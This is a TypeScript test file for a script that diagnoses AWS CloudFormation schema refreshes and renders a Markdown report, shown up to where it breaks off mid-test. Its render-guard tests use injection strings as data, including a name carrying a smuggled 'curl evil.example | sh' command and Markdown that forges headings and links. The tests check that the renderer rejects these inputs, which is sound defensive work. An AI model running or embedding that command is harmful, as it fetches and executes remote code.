import { describe, it, expect, beforeAll } from 'vite-plus/test';
import { execFileSync, spawnSync } from 'node:child_process';
import {
  cpSync,
  existsSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  readdirSync,
  realpathSync,
  rmSync,
  statSync,
  symlinkSync,
  writeFileSync,
} from 'node:fs';
import { tmpdir } from 'node:os';
import { join, dirname } from 'node:path';
import { fileURLToPath } from 'node:url';
import { GAP_REMEDY } from '../../../scripts/gen-sdk-attr-coverage.js';
import { loadEnrichmentSwitch } from '../../../scripts/gen-enrichment-coverage.js';
import {
  comparePrimaryIdentifier,
  comparePropertySets,
  findDeclarationCandidates,
  mapTypesToProviderFiles,
  parseDeclaredProperties,
  parseSdkUnwiredByType,
  pairRenames,
  NESTED_KEY_FAILURE_RE,
  parseNestedKeyDivergences,
  renderDetail,
  renderKey,
  buildSdkLag,
  classifyRemovedProperty,
  countDecisions,
  partitionSettledRemovals,
  parseDefinitionMemberMissing,
  partitionPendingSdkBump,
  pendingBumpGroups,
  writeAutoTolerated,
  loadEvidenceDeps,
  classifyArgs,
  NOT_IMPLEMENTED_RATIONALE,
  UMBRELLA_EMPTY_SENTINEL,
  renderUmbrellaChecklist,
  renderUmbrellaDocument,
  CHECK_GUIDANCE,
  KNOWN_FLAGS,
  parseStickyCcMigrationExempt,
  parseCcFallbackOptOuts,
  parseNonProvisionableTypes,
  parseSdkNonProvisionableTypes,
  loadNoCloudControlHandlerTypes,
  renderChangelogFragment,
  PR_NUMBER_PLACEHOLDER,
  CYCLE_PLACEHOLDER,
  CHANGELOG_ENTRY_LIMIT,
  committedVersions,
  assertFixtureFloor,
  collectFixtureDeltas,
  loadDeclaredProperties,
  UNREADABLE,
  clientsForType,
  sdkClientVersions,
  renderDiagnosis,
  renderName,
  parseWireMissingNested,
  WIRE_MISSING_NESTED,
  sdkModelsMember,
  sdkVersionLag,
  readProviderRegistrationSource,
} from '../../../scripts/diagnose-schema-refresh.mjs';
import { classifyCoverage } from '../provisioning/_property-coverage-utils.js';
import { WIRE_MISSING_NESTED as HARNESS_WIRE_MISSING_NESTED } from '../provisioning/sdk-wire-harness.js';
import { readEntries } from '../../../scripts/assemble-changelog.js';
import {
  providerWiresProperty,
  typedSdkMember,
} from '../../../scripts/offline-property-evidence.ts';

const REPO_ROOT = join(dirname(fileURLToPath(import.meta.url)), '..', '..', '..');

/**
 * The live backfill map may be empty or hold rows, so renderer arms are pinned on synthetic copies
 * of the real module.
 */
const SYNTHETIC_PENDING_PROPERTY = 'SyntheticPendingProperty';
const FINISHED_SDK_UNWIRED = 'sdkUnwired: new Map<string, string>(),';

function withSyntheticPendingRow(generated: string): { source: string; type: string } {
  const at = generated.indexOf(FINISHED_SDK_UNWIRED);
  if (at === -1) throw new Error('no finished type to add a pending row to: the generated shape changed');
  const type = [...generated.slice(0, at).matchAll(/\[\s*'([A-Z][\w:]+)'\s*,\s*\{/g)].at(-1)?.[1];
  if (type === undefined) throw new Error('the finished type has no name: the generated shape changed');
  const row = `sdkUnwired: new Map<string, string>([['${SYNTHETIC_PENDING_PROPERTY}', '${NOT_IMPLEMENTED_RATIONALE}']]),`;
  return {
    source: generated.slice(0, at) + row + generated.slice(at + FINISHED_SDK_UNWIRED.length),
    type,
  };
}

function withoutPendingRows(generated: string): string {
  return generated.split(`'${NOT_IMPLEMENTED_RATIONALE}'`).join("'settled by a synthetic decision'");
}

function coverageCorpus(generated: string): string {
  const root = mkdtempSync(join(tmpdir(), 'cdkd-coverage-corpus-'));
  cpSync(join(REPO_ROOT, 'scripts'), join(root, 'scripts'), { recursive: true });
  mkdirSync(join(root, 'src/provisioning'), { recursive: true });
  writeFileSync(join(root, 'src/provisioning/property-coverage.generated.ts'), generated);
  // realpath: the script runs main() only if its URL matches argv[1]; a symlinked tmpdir (macOS
  // /var) renders nothing.
  return realpathSync(root);
}

const realCoverageSource = (): string =>
  readFileSync(join(REPO_ROOT, 'src/provisioning/property-coverage.generated.ts'), 'utf8');

const fixture = (properties: string[], readOnly: string[] = [], createOnly: string[] = []) =>
  JSON.stringify({
    resourceType: 'AWS::Test::Type',
    generatedAt: '2026-01-01',
    properties,
    readOnlyProperties: readOnly,
    createOnlyProperties: createOnly,
  });

describe('comparePropertySets', () => {
  it('separates removals, additions, and the writable subset of additions', () => {
    const delta = comparePropertySets(
      fixture(['Keep', 'Gone']),
      fixture(['Keep', 'NewWritable', 'NewReadOnly'], ['NewReadOnly'])
    );
    expect(delta.removed).toEqual(['Gone']);
    expect(delta.added).toEqual(['NewWritable', 'NewReadOnly']);
    expect(delta.writableAdded).toEqual(['NewWritable']);
  });

  it('reports nothing for an unchanged type', () => {
    const delta = comparePropertySets(fixture(['A']), fixture(['A']));
    expect(delta).toEqual({
      removed: [],
      added: [],
      writableAdded: [],
      createOnlyAdded: [],
      writableRemoved: [],
    });
  });

  it('marks which writable additions the refreshed schema calls create-only', () => {
    const delta = comparePropertySets(
      fixture(['Keep']),
      fixture(['Keep', 'Immutable', 'Mutable'], [], ['Immutable'])
    );
    expect(delta.writableAdded).toEqual(['Immutable', 'Mutable']);
    expect(delta.createOnlyAdded).toEqual(['Immutable']);
  });

  it('separates the WRITABLE removals, since a read-only one was never sendable', () => {
    const delta = comparePropertySets(
      fixture(['Keep', 'WasSendable', 'WasComputed'], ['WasComputed']),
      fixture(['Keep'])
    );
    expect(delta.removed).toEqual(['WasSendable', 'WasComputed']);
    expect(delta.writableRemoved).toEqual(['WasSendable']);
  });

  it('does not report a create-only addition that is read-only', () => {
    const delta = comparePropertySets(
      fixture(['Keep']),
      fixture(['Keep', 'Computed'], ['Computed'], ['Computed'])
    );
    expect(delta.writableAdded).toEqual([]);
    expect(delta.createOnlyAdded).toEqual([]);
  });
});

describe('parseNestedKeyDivergences', () => {
  it('captures the finding line FIELD BY FIELD, not as one opaque string', () => {
    const { divergences, unparsedFailure } = parseNestedKeyDivergences(
      [
        'nested-key-coverage: FAILED',
        '  AWS::Glue::Connection: OAuth2Credentials [definition-member-missing] (SDK interface `OAuth2Properties` has no member)',
        '  AWS::CloudFront::Distribution: DefaultCacheBehavior.AllowedMethods [array-vs-wrapper] (SDK models `AllowedMethods`)',
        'some unrelated trailing line',
      ].join('\n')
    );
    expect(unparsedFailure).toBe(false);
    expect(divergences).toHaveLength(2);
    expect(divergences[0]!.resourceType).toBe('AWS::Glue::Connection');
    expect(divergences[0]!.nestedKey).toBe('OAuth2Credentials');
    expect(divergences[0]!.bucket).toBe('definition-member-missing');
    expect(divergences[0]!.detail).toContain('has no member');
    expect(divergences[1]!.bucket).toBe('array-vs-wrapper');
    expect(divergences[1]!.nestedKey).toBe('DefaultCacheBehavior.AllowedMethods');
    expect(divergences[1]!.detail).toBe('SDK models `AllowedMethods`');
  });

  it('returns nothing, and no failure flag, for output with no findings', () => {
    expect(parseNestedKeyDivergences('nested-key-coverage: OK — 0 divergences')).toEqual({
      divergences: [],
      unparsedFailure: false,
    });
  });

  it('FLAGS a failure it could not read, in every mode the checker announces one', () => {
    for (const failing of [
      'nested-key-coverage: FAIL — nested CFn->SDK shape divergence(s) detected.',
      'nested-key-coverage: FAIL — stale NESTED_KEY_ALLOW_LIST entr(ies) match no audited key',
      'nested-key-coverage: FAIL — stale segmentRenames entr(ies) no longer resolve anything',
      'nested-key-coverage: failed — Cannot find module',
    ]) {
      const out = parseNestedKeyDivergences(failing);
      expect(out.divergences).toEqual([]);
      expect(out.unparsedFailure, `did not flag: ${failing}`).toBe(true);
    }
  });

  it('flags a PARTIAL parse, not only a total one', () => {
    const out = parseNestedKeyDivergences(
      [
        'nested-key-coverage: FAIL — nested CFn->SDK shape divergence(s) detected.',
        '  AWS::CloudFront::Distribution: AllowedMethods [array-vs-wrapper]',
        '  AWS::Glue::Connection: OAuth2Props [definition-member-missing]',
        '  AWS::S3::Bucket: a key with spaces [definition-member-missing]',
        '  AWS::S3::Bucket: Some.Key [newBucket]',
        '  AWS::S3::Bucket: Other.Key [definition-member-missing] (detail).',
      ].join('\n')
    );
    expect(out.divergences.length).toBe(2);
    expect(out.unparsedFailure, 'three findings were dropped silently').toBe(true);
  });

  it('flags a checker that failed with NO announcement at all, via its exit code', () => {
    for (const output of ['', 'error: task "audit:nested-key-coverage:check" not found\n']) {
      expect(parseNestedKeyDivergences(output, 1).unparsedFailure, `rc=1: ${output}`).toBe(true);
      expect(parseNestedKeyDivergences(output, 0).unparsedFailure, `rc=0: ${output}`).toBe(false);
    }
  });

  it('does not flag a failure when it DID read findings out of one', () => {
    const out = parseNestedKeyDivergences(
      'nested-key-coverage: FAIL — nested CFn->SDK shape divergence(s) detected.\n' +
        '  AWS::CloudFront::Distribution: AllowedMethods [array-vs-wrapper]\n'
    );
    expect(out.divergences).toHaveLength(1);
    expect(out.unparsedFailure).toBe(false);
  });

  it('pins its failure pattern against the checker that produces the text', () => {
    const producer = readFileSync(
      join(REPO_ROOT, 'scripts/gen-nested-key-coverage.ts'),
      'utf8'
    );
    const announcements = [...producer.matchAll(/nested-key-coverage: (?:FAIL|failed)/g)].map(
      (m) => m[0]
    );
    expect(announcements.length, 'the checker no longer announces failure this way').toBeGreaterThanOrEqual(4);
    for (const announcement of new Set(announcements)) {
      expect(NESTED_KEY_FAILURE_RE.test(announcement), `unmatched: ${announcement}`).toBe(true);
    }
  });
});

describe('parseDeclaredProperties', () => {
  const REAL_GENERATED = join(REPO_ROOT, 'src/provisioning/property-coverage.generated.ts');

  it('reads the REAL generated module, including its `new Set<string>([` shape', () => {
    const declared = parseDeclaredProperties(readFileSync(REAL_GENERATED, 'utf8'));
    // Compare with the module's own entry count: a fixed floor misses a partial parse.
    const entryCount = (readFileSync(REAL_GENERATED, 'utf8').match(/\[\s*'AWS::[\w:]+',\s*\{/g) ?? [])
      .length;
    expect(entryCount).toBeGreaterThan(100);
    expect(declared.size).toBe(entryCount);
    expect(declared.get('AWS::CloudFormation::WaitConditionHandle')!.size).toBe(0);
    expect(declared.get('AWS::BedrockAgentCore::Evaluator')!.has('EvaluatorConfig')).toBe(true);
    const route53 = declared.get('AWS::Route53::RecordSet');
    expect(route53, 'AWS::Route53::RecordSet left the generated table').toBeDefined();
    expect(route53!.has('AliasTarget')).toBe(true);
  });

  it('REFUSES a non-empty module it parsed nothing from', () => {
    expect(() => parseDeclaredProperties('export const X = 1;\n')).toThrow(
      /parsed to zero types/
    );
  });

  it('REFUSES a module whose declaration shape it no longer recognises', () => {
    const mutated = readFileSync(REAL_GENERATED, 'utf8').replaceAll('handled:', 'handledProps:');
    expect(() => parseDeclaredProperties(mutated)).toThrow(/recognised the declaration shape/);
  });

  it('REFUSES a PARTIAL shortfall, not only a total collapse', () => {
    const real = readFileSync(REAL_GENERATED, 'utf8');
    // Rename `handled:` inside an entry: the type declaration's occurrence comes first and changes
    // no entry.
    const firstEntry = real.search(/\[\s*'AWS::[\w:]+',\s*\{/);
    expect(firstEntry, 'no type entry found').toBeGreaterThan(-1);
    const at = real.indexOf('handled:', firstEntry);
    expect(at, 'the generated module no longer uses this shape').toBeGreaterThan(-1);
    const mutated = real.slice(0, at) + 'handledProps:' + real.slice(at + 'handled:'.length);
    expect(parseDeclaredProperties(real).size).toBeGreaterThan(100);
    expect(() => parseDeclaredProperties(mutated)).toThrow(/recognised the declaration shape/);
  });

  it('reads the `sdkUnwired` rows of the REAL generated module (parseSdkUnwiredByType)', () => {
    const real = readFileSync(REAL_GENERATED, 'utf8');
    const live = parseSdkUnwiredByType(real);
    const { source, type } = withSyntheticPendingRow(real);
    const groups = parseSdkUnwiredByType(source);
    expect(groups.length, 'the added row did not parse as one more group').toBe(live.length + 1);
    expect(groups.find((g) => g.type === type)?.properties).toEqual([SYNTHETIC_PENDING_PROPERTY]);
    for (const group of live) expect(group.properties.length, group.type).toBeGreaterThan(0);
    expect(parseSdkUnwiredByType(withoutPendingRows(source))).toEqual([]);
  });

  it('accepts a type declaring NOTHING, which is not the same as an unread one', () => {
    const declared = parseDeclaredProperties(readFileSync(REAL_GENERATED, 'utf8'));
    const empties = [...declared.values()].filter((set) => set.size === 0).length;
    expect(empties, 'no empty-set entry left — this case no longer covers that shape').toBeGreaterThan(0);
  });

  it('REFUSES a MISSING module rather than reading it as an empty one', () => {
    const dir = mkdtempSync(join(tmpdir(), 'cdkd-noroot-'));
    try {
      expect(() => loadDeclaredProperties(dir)).toThrow(/is missing/);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  it('loads the real module through the same path main() uses', () => {
    expect(loadDeclaredProperties().size).toBeGreaterThan(100);
  });

  it('returns an empty map for genuinely empty input, without throwing', () => {
    expect(parseDeclaredProperties('').size).toBe(0);
  });
});

describe('mapTypesToProviderFiles', () => {

  it('resolves both registration shapes against the REAL registration file', () => {
    const map = mapTypesToProviderFiles(readProviderRegistrationSource(REPO_ROOT));
    expect(map.size).toBeGreaterThan(100);
    expect(map.get('AWS::Route53::RecordSet')).toBe(
      'src/provisioning/providers/route53-provider.ts'
    );
    expect(map.get('AWS::CodeCommit::Repository')).toBe(
      'src/provisioning/providers/codecommit-repository-provider.ts'
    );
  });

  it('returns nothing for a source with no registrations', () => {
    expect(mapTypesToProviderFiles('export function registerAllProviders() {}').size).toBe(0);
  });
});

describe('findDeclarationCandidates', () => {
  it('is scoped to the provider serving the type, not the whole directory', () => {
    // Use `AliasTarget`, not `GeoProximityLocation`, which AWS removed from the schema and whose
    // declaration may be retired.
    const hits = findDeclarationCandidates(
      'AliasTarget',
      'src/provisioning/providers/route53-provider.ts',
      'AWS::Route53::RecordSet',
      REPO_ROOT
    );
    expect(hits.length).toBeGreaterThan(0);
    for (const hit of hits) {
      expect(
        hit.startsWith('src/provisioning/providers/route53-provider.ts:') ||
          hit.startsWith('src/provisioning/providers/route53/'),
        hit
      ).toBe(true);
    }
  });

  it("reads a split provider's companion files, named by their own path", () => {
    const hits = findDeclarationCandidates(
      'StageName',
      'src/provisioning/providers/apigateway-provider.ts',
      undefined,
      REPO_ROOT
    );
    expect(hits.some((h) => h.startsWith('src/provisioning/providers/apigateway/stage.ts:'))).toBe(
      true
    );
  });

  it('returns nothing rather than guessing when the owning provider is unknown', () => {
    expect(findDeclarationCandidates('Whatever', undefined, undefined, REPO_ROOT)).toEqual([]);
  });

  it('scopes to the TYPE block inside a provider file serving several types', () => {
    // Keep `Tags`: it occurs before, inside and after the type block, so dropping either window
    // bound fails.
    const type = 'AWS::Glue::Connection';
    const file = 'src/provisioning/providers/glue-provider.ts';
    const own = (hits: string[]): string[] => hits.filter((h) => h.startsWith(`${file}:`));
    const scoped = own(findDeclarationCandidates('Tags', file, type, REPO_ROOT));
    const unscoped = own(findDeclarationCandidates('Tags', file, undefined, REPO_ROOT));
    expect(scoped.length, 'the type block yielded nothing — scoping window is wrong').toBeGreaterThan(0);
    expect(
      unscoped.length,
      'unscoped == scoped — this property cannot discriminate; pick one that occurs outside the block'
    ).toBeGreaterThan(scoped.length);
    const lines = readFileSync(join(REPO_ROOT, file), 'utf8').split('\n');
    const start = lines.findIndex((l) => l.includes(`'${type}'`));
    const nextType = lines.findIndex(
      (l, i) => i > start && /'AWS::[A-Za-z0-9]+::[A-Za-z0-9]+'/.test(l)
    );
    for (const hit of scoped) {
      const lineNo = Number(hit.split(':')[1]);
      expect(lineNo).toBeGreaterThan(start);
      if (nextType !== -1) expect(lineNo).toBeLessThanOrEqual(nextType);
    }
  });
});

describe('sdkModelsMember', () => {
  it('consults the client the OWNING provider imports', () => {
    const evidence = sdkModelsMember(
      'AliasTarget',
      'src/provisioning/providers/route53-provider.ts',
      REPO_ROOT
    );
    expect(evidence, 'no SDK client resolved for the Route53 provider').toBeDefined();
    expect(evidence!.client).toBe('@aws-sdk/client-route-53');
    expect(evidence!.modelled).toBe(true);
  });

  it('reports NOT modelled for a name no client carries', () => {
    const evidence = sdkModelsMember(
      'CdkdDefinitelyNotAnSdkMemberName',
      'src/provisioning/providers/route53-provider.ts',
      REPO_ROOT
    );
    expect(evidence!.modelled).toBe(false);
  });

  it('is CASE-INSENSITIVE — the defect that leaned toward deleting a live declaration', () => {
    const evidence = sdkModelsMember(
      'RestApiId',
      'src/provisioning/providers/apigateway-provider.ts',
      REPO_ROOT
    );
    expect(evidence, 'no SDK client resolved for the API Gateway provider').toBeDefined();
    expect(evidence!.modelled).toBe(true);
  });

  it('consults EVERY imported client, not just the first', () => {
    // A name no client has, so the scan cannot stop at the first client.
    const evidence = sdkModelsMember(
      'CdkdNoSuchMemberAnywhere',
      'src/provisioning/providers/lambda-function-provider.ts',
      REPO_ROOT
    );
    expect(evidence!.modelled).toBe(false);
    expect(evidence!.consulted!.length).toBeGreaterThan(1);
  });

  it('refuses a property name it would have to rewrite to search for', () => {
    expect(
      sdkModelsMember('Foo.Bar', 'src/provisioning/providers/route53-provider.ts', REPO_ROOT)
    ).toBeUndefined();
  });

  it('answers undefined rather than guessing when the provider is unknown', () => {
    expect(sdkModelsMember('X', undefined, REPO_ROOT)).toBeUndefined();
  });
});

describe('sdkVersionLag', () => {
  it('settles the lag question in both directions', () => {
    expect(sdkVersionLag('x', '3.1.0', () => '3.9.0\n')).toEqual({
      installed: '3.1.0',
      latest: '3.9.0',
      behind: true,
    });
    expect(sdkVersionLag('x', '3.9.0', () => '3.9.0\n')!.behind).toBe(false);
  });

  it('degrades to silence on a network failure or junk answer', () => {
    expect(
      sdkVersionLag('x', '3.1.0', () => {
        throw new Error('offline');
      })
    ).toBeUndefined();
    expect(sdkVersionLag('x', '3.1.0', () => 'npm ERR! 404')).toBeUndefined();
    expect(sdkVersionLag('x', undefined, () => '3.9.0')).toBeUndefined();
  });
});

describe('pairRenames', () => {
  it('pairs a removal with a similarly-named addition', () => {
    expect(pairRenames('Id', ['RepositoryId'])).toEqual(['RepositoryId']);
    expect(pairRenames('GeoProximityLocation', ['GeoProximityLocationV2'])).toEqual([
      'GeoProximityLocationV2',
    ]);
  });

  it('refuses an empty name rather than pairing it with everything', () => {
    expect(pairRenames('', ['Alpha', 'Beta'])).toEqual([]);
  });

  it('does NOT pair an unrelated addition', () => {
    expect(pairRenames('Id', ['Tags', 'Name', 'CapacityProviderConfiguration'])).toEqual([]);
  });

  it('is PREFIX/SUFFIX, not containment — the rule the rename signal rests on', () => {
    // `ProviderIdentity` contains `Id` but neither starts nor ends with it, separating this rule
    // from includes().
    expect(
      'CapacityProviderConfiguration'.includes('Id'),
      'the old anchor still cannot discriminate'
    ).toBe(false);
    expect('ProviderIdentity'.includes('Id'), 'this anchor no longer contains the needle').toBe(
      true
    );
    expect(pairRenames('Id', ['ProviderIdentity'])).toEqual([]);
    expect(pairRenames('Id', ['RepositoryId', 'IdArn'])).toEqual(['RepositoryId', 'IdArn']);
  });

  it('pairs nothing when the refresh added nothing writable', () => {
    expect(pairRenames('Id', [])).toEqual([]);
  });
});

describe('renderName', () => {
  it('rejects a name carrying Markdown rather than rendering it', () => {
    expect(renderName('WarmUpConfiguration')).toBe('`WarmUpConfiguration`');
    const poisoned = renderName('Foo`\n\n## Nothing in this refresh needs a decision');
    expect(poisoned).not.toContain('##');
    expect(poisoned).toContain('rejected');
  });
});

describe('renderDiagnosis', () => {
  const removedEntry = {
    resourceType: 'AWS::Route53::RecordSet',
    properties: ['GeoProximityLocation'],
    candidates: { GeoProximityLocation: ['src/provisioning/providers/route53-provider.ts:274'] },
    sdk: {
      GeoProximityLocation: {
        client: '@aws-sdk/client-route-53',
        modelled: true,
        version: '3.1018.0',
      },
    },
  };

  it('an array-vs-wrapper alone renders the wrapping step, not the SDK-lag procedure', () => {
    const md = renderDiagnosis({
      removed: [],
      writableAdded: [],
      divergences: [
        {
          resourceType: 'AWS::CloudFront::Distribution',
          nestedKey: 'NewList',
          bucket: 'array-vs-wrapper',
          detail: 'SDK wraps it as `NewLists` ({ Quantity, Items })',
        },
      ],
      skipped: [],
    });
    expect(md).toContain('For an `array-vs-wrapper`');
    expect(md).not.toContain('For a `definition-member-missing`');
    expect(md).not.toContain('Installed vs published');
  });

  it('names the property, the site, and which way the SDK evidence leans', () => {
    const md = renderDiagnosis({
      removed: [removedEntry],
      writableAdded: [],
      divergences: [],
      skipped: [],
    });
    expect(md).toContain('GeoProximityLocation');
    expect(md).toContain('route53-provider.ts:274');
    expect(md).toContain('@aws-sdk/client-route-53');
    expect(md).toContain('still models this name');
    expect(md).toContain('bogusTolerated');
    expect(md).toContain('3.1018.0');
  });

  it('leans the other way — and warns about renames — when the SDK dropped it too', () => {
    const md = renderDiagnosis({
      removed: [
        {
          ...removedEntry,
          sdk: { GeoProximityLocation: { client: '@aws-sdk/client-route-53', modelled: false } },
        },
      ],
      writableAdded: [],
      divergences: [],
      skipped: [],
    });
    expect(md).toContain('no longer models this name');
    expect(md).toContain('retiring the declaration');
    expect(md).toContain('rename would look identical');
  });

  it('says so plainly when no evidence could be gathered', () => {
    const md = renderDiagnosis({
      removed: [{ ...removedEntry, sdk: { GeoProximityLocation: undefined } }],
      writableAdded: [],
      divergences: [],
      skipped: [],
    });
    expect(md).toContain('SDK evidence: none');
  });

  it('flags a RENAME when the same refresh added a name to the same type', () => {
    const md = renderDiagnosis({
      removed: [
        {
          resourceType: 'AWS::CodeCommit::Repository',
          properties: ['Id'],
          candidates: { Id: ['src/provisioning/providers/codecommit-repository-provider.ts:10'] },
          sdk: { Id: { client: '@aws-sdk/client-codecommit', modelled: false, version: '3.0.0' } },
          renameCandidates: { Id: ['RepositoryId'] },
        },
      ],
      writableAdded: [
        { resourceType: 'AWS::CodeCommit::Repository', properties: ['RepositoryId'] },
      ],
      divergences: [],
      skipped: [],
    });
    expect(md).toContain('Possibly a RENAME');
    expect(md).toContain('RepositoryId');
  });

  it('does NOT call a READ-ONLY addition a rename, whatever the caller passed', () => {
    const md = renderDiagnosis({
      removed: [
        {
          resourceType: 'AWS::CodeCommit::Repository',
          properties: ['Id'],
          candidates: { Id: ['src/provisioning/providers/codecommit-repository-provider.ts:10'] },
          renameCandidates: { Id: ['RepositoryId'] },
        },
      ],
      writableAdded: [],
      divergences: [],
      skipped: [],
    });
    expect(md).not.toContain('Possibly a RENAME');
    expect(md).not.toContain('RepositoryId');
  });

  it('does NOT claim a rename when the refresh added nothing to that type', () => {
    const md = renderDiagnosis({
      removed: [{ ...removedEntry, renameCandidates: { GeoProximityLocation: [] } }],
      writableAdded: [],
      divergences: [],
      skipped: [],
    });
    expect(md).not.toContain('a RENAME');
  });

  it('carries the installed SDK version, since "not modelled" is only as current as it', () => {
    const md = renderDiagnosis({
      removed: [removedEntry],
      writableAdded: [],
      divergences: [],
      skipped: [],
    });
    expect(md).toContain('3.1018.0');
  });

  it('gives paste-able steps for BOTH classes, not just a classification', () => {
    const md = renderDiagnosis({
      removed: [removedEntry],
      writableAdded: [],
      divergences: [
        { resourceType: 'AWS::Glue::Connection', nestedKey: 'SomeKey', bucket: 'definition-member-missing', detail: '' },
      ],
      unresolvedSdkLag: [
        { resourceType: 'AWS::Glue::Connection', nestedKey: 'SomeKey', bucket: 'definition-member-missing', detail: '' },
      ],
      skipped: [],
    });
    expect(md).toContain('aws cloudformation describe-type');
    expect(md).toContain('vp test run property-coverage');
    expect(md).toContain('npm view @aws-sdk/client-');
    expect(md).toContain('audit:nested-key-coverage:check');
    expect(md).toContain('vp test run sdk-wire-coverage');
  });

  it('says the lag reading is RULED OUT when the client is current', () => {
    const md = renderDiagnosis({
      removed: [],
      writableAdded: [],
      divergences: [
        { resourceType: 'AWS::Glue::Connection', nestedKey: 'SomeKey', bucket: 'definition-member-missing', detail: '' },
      ],
      skipped: [],
      sdkLag: [
        {
          client: '@aws-sdk/client-glue',
          resourceType: 'AWS::Glue::Connection',
          installed: '3.9.0',
          latest: '3.9.0',
          behind: false,
          matched: true,
        },
      ],
    });
    expect(md).toContain('is current');
    expect(md).toContain('ruled out');
  });

  it('says the lag reading is LIVE, without claiming a bump would fix it', () => {
    const md = renderDiagnosis({
      removed: [],
      writableAdded: [],
      divergences: [
        { resourceType: 'AWS::Glue::Connection', nestedKey: 'SomeKey', bucket: 'definition-member-missing', detail: '' },
      ],
      skipped: [],
      sdkLag: [
        {
          client: '@aws-sdk/client-glue',
          resourceType: 'AWS::Glue::Connection',
          installed: '3.1018.0',
          latest: '3.1127.0',
          behind: true,
          matched: true,
        },
      ],
    });
    expect(md).toContain('3.1018.0');
    expect(md).toContain('3.1127.0');
    expect(md).toContain('LIVE');
    expect(md).not.toContain('would fix');
  });

  it('names read-only additions as needing nothing, since the diff still shows them', () => {
    const md = renderDiagnosis({
      removed: [],
      writableAdded: [],
      readOnlyAddedCount: 6,
      divergences: [],
      skipped: [],
    });
    expect(md).toContain('Read-only properties AWS added (6)');
    expect(md).toContain('nothing to do');
  });

  it('reports an additions-only cycle as needing no decision', () => {
    const md = renderDiagnosis({
      removed: [],
      writableAdded: [{ resourceType: 'AWS::CloudWatch::Alarm', properties: ['WarmUpConfiguration'] }],
      divergences: [],
      skipped: [],
    });
    expect(md).toContain('Nothing in this refresh needs a decision');
    expect(md).toContain('WarmUpConfiguration');
    expect(md).toContain('no decision needed');
  });

  it('always closes by naming who chooses what is left, and why', () => {
    const md = renderDiagnosis({
      removed: [],
      writableAdded: [],
      divergences: [],
      skipped: [],
    });
    expect(md).toContain('chosen by you');
    expect(md).toContain('UNCERTAINTY');
    expect(md, 'the closing note no longer says what the job settles itself').toMatch(
      /reachable from an operation\nINPUT in this type’s own client/
    );
    expect(md, 'the closing note no longer names the wiring test').toMatch(
      /the provider READS it off the template/
    );
    expect(md, 'the note no longer says an absence concludes nothing').toContain(
      'Absent evidence is never'
    );
    expect(md, 'the retired claim is back').not.toContain('deliberately not made here');
    expect(md, 'the retired, unsound summary of the rule is back').not.toMatch(
      /SDK still declares the member AND the provider still/
    );
  });

  it('renders every divergence field, and names both options', () => {
    const md = renderDiagnosis({
      removed: [],
      writableAdded: [],
      divergences: [
        {
          resourceType: 'AWS::Glue::Connection',
          nestedKey: 'OAuth2Properties.OAuth2Credentials',
          bucket: 'definition-member-missing',
          detail: 'SDK interface `OAuth2Properties` has no member',
        },
      ],
      skipped: [],
    });
    expect(md).toContain('AWS::Glue::Connection');
    expect(md).toContain('OAuth2Properties.OAuth2Credentials');
    expect(md).toContain('definition-member-missing');
    expect(md).toContain('has no member');
    expect(md).toContain('NESTED_KEY_ALLOW_LIST');
    expect(md).toContain('installed');
  });

  it('lists types the public bundle does not carry', () => {
    const md = renderDiagnosis({
      removed: [],
      writableAdded: [],
      divergences: [],
      skipped: ['AWS::BedrockAgentCore::Browser'],
    });
    expect(md).toContain('AWS::BedrockAgentCore::Browser');
    expect(md).toContain('Not refreshed');
  });
});

describe('the render guards, at every site that reaches Markdown', () => {
  const POISON = 'Foo`\n\n## Nothing in this refresh needs a decision';
  const POISON_TYPE = 'AWS::X::Y`\n\n## Nothing in this refresh needs a decision';

  it('rejects a hostile name in every position a bundle-derived name reaches', () => {
    const md = renderDiagnosis({
      removed: [
        {
          resourceType: POISON_TYPE,
          properties: [POISON],
          candidates: { [POISON]: [] },
          renameCandidates: { [POISON]: [POISON] },
          providerPath: 'src/provisioning/providers/glue-provider.ts',
        },
      ],
      writableAdded: [{ resourceType: POISON_TYPE, properties: [POISON] }],
      divergences: [
        {
          resourceType: POISON_TYPE,
          nestedKey: POISON,
          bucket: 'definition-member-missing',
          // Keep detail non-empty: an empty one short-circuits and never reaches renderDetail.
          detail: 'SDK has `X`',
        },
      ],
      unreadable: ['AWS-X-Y`\n\n## Nothing in this refresh needs a decision.json'],
      failedChecks: [POISON_TYPE],
      autoTolerated: [{ resourceType: POISON_TYPE, property: POISON, rationale: 'SDK has `X`' }],
      alreadyTolerated: [
        { resourceType: POISON_TYPE, property: POISON, rationale: 'SDK has `X`' },
      ],
      skipped: [POISON],
      sdkLag: [
        {
          resourceType: POISON_TYPE,
          client: '@aws-sdk/client-glue',
          installed: '3.0.0',
          latest: '3.1.0',
          behind: true,
          matched: true,
        },
        {
          resourceType: POISON_TYPE,
          client: '@aws-sdk/client-ec2',
          installed: '3.0.0',
          latest: '3.0.0',
          behind: false,
          matched: true,
        },
      ],
    });
    const rejections = (md.match(/\[(?:name|key) rejected: unexpected characters\]/g) ?? []).length;
    expect(rejections, 'a call site is interpolating a bundle-derived name raw').toBe(16);
    expect(md, 'renderDetail was bypassed at its call site').not.toContain('SDK has `X`');
    expect(md).toContain('SDK has X');
    expect(md).not.toMatch(/^## Nothing in this refresh needs a decision$/m);
  });

  it('keeps a hostile name out of the rendered report', () => {
    const md = renderDiagnosis({
      removed: [
        {
          resourceType: "AWS::X::Y'; curl evil.example | sh; echo '",
          properties: ["Name'; curl evil.example | sh; echo '"],
          candidates: {},
        },
      ],
      writableAdded: [],
      divergences: [],
      skipped: [],
    });
    expect(md).not.toContain('curl evil.example');
    expect(md).toMatch(/rejected/i);
  });

  it('renderKey admits a real nested path and refuses a span-breaking one', () => {
    expect(renderKey('DistributionConfig.Origins.Items.CustomHeaders')).toBe(
      '`DistributionConfig.Origins.Items.CustomHeaders`'
    );
    expect(renderKey('#top')).toBe('`#top`');
    expect(renderKey('Foo`bar')).toContain('rejected');
    expect(renderKey('Foo [x](https://evil.example)')).toContain('rejected');
  });


  it('renderDetail strips what could end the line, and keeps the prose', () => {
    expect(renderDetail('SDK has `OAuth2Properties`, but the provider never writes it')).toBe(
      'SDK has OAuth2Properties, but the provider never writes it'
    );
    expect(renderDetail('x\n## Forged')).not.toContain('\n');
  });
});

describe('the failed-checks verdict', () => {
  it('names EVERY failed check, not just the one that was noticed first', () => {
    const md = renderDiagnosis({
      removed: [],
      writableAdded: [],
      readOnlyAddedCount: 2,
      divergences: [],
      failedChecks: ['audit:sdk-attr-coverage:check', 'audit:enrichment-coverage:check'],
